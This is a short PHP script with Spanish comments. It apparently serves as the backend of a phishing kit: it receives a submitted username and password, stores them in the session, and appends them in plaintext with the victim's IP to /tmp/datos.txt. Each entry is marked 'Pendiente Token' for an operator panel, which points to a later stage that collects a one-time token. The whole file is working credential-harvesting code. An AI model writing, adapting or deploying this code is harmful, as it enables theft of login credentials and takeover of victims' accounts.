<?php
session_start();

// IMPORTANTE: En producción, los errores NO deben mostrarse en pantalla.
// Descomenta las siguientes líneas solo si necesitas depurar.
// ini_set('display_errors', 1);
// error_reporting(E_ALL);

// Nos aseguramos de que solo se ejecute si es una petición POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // 1. Capturamos y limpiamos los datos de entrada
    // ⚠️ CORREGIDO: ahora se leen 'usuario' y 'contrasena' (los nombres del nuevo index.php)
    $usuario = isset($_POST['usuario'])    ? trim($_POST['usuario'])    : 'No capturado';
    $clave   = isset($_POST['contrasena']) ? trim($_POST['contrasena']) : 'No capturado';

    // Sanitización básica para evitar inyección de código en los logs
    $usuario = htmlspecialchars($usuario, ENT_QUOTES, 'UTF-8');
    $clave   = htmlspecialchars($clave,   ENT_QUOTES, 'UTF-8');

    // 2. Capturamos la IP real (Esencial en Render porque usa balanceadores de carga)
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'IP Desconocida';
    
    // Si hay múltiples IPs en el header (X-Forwarded-For), tomamos la primera
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }
    $ip_cliente = trim($ip_cliente);

    // 3. Guardamos en SESIÓN (CRUCIAL para que procesar.php pueda leer los datos después)
    $_SESSION['usuario'] = $usuario;
    $_SESSION['clave']   = $clave;
    $_SESSION['ip']      = $ip_cliente;

    // 4. Creamos el registro con el formato que espera el panel.php
    // ⚠️ IMPORTANTE: el panel.php busca "Usuario/Cuenta:" y "Estado: Pendiente Token"
    $fecha = date("Y-m-d H:i:s");
    $registro = "Fecha: {$fecha} | IP: {$ip_cliente} | Usuario/Cuenta: {$usuario} | Clave: {$clave} | Estado: Pendiente Token\n";

    // 5. Definimos la ruta del archivo en /tmp (única ruta escribible en Render)
    $ruta = "/tmp/datos.txt";
    
    // Nos aseguramos de que el archivo exista (o lo creamos si no está)
    if (!file_exists($ruta)) {
        @file_put_contents($ruta, "");
    }
    
    // 6. Escribimos el registro de forma segura
    // Usamos LOCK_EX para evitar que múltiples peticiones simultáneas corrompan el archivo
    $resultado = @file_put_contents($ruta, $registro, FILE_APPEND | LOCK_EX);

    // 7. Enviamos la respuesta al JavaScript del index.php
    if ($resultado !== false) {
        echo "OK";
    } else {
        http_response_code(500);
        echo "ERROR_ESCRITURA";
    }
    
    exit();

} else {
    // Si alguien intenta acceder directamente a este archivo sin POST, lo bloqueamos
    http_response_code(405); // Método no permitido
    echo "Método no permitido";
    exit();
}
?>
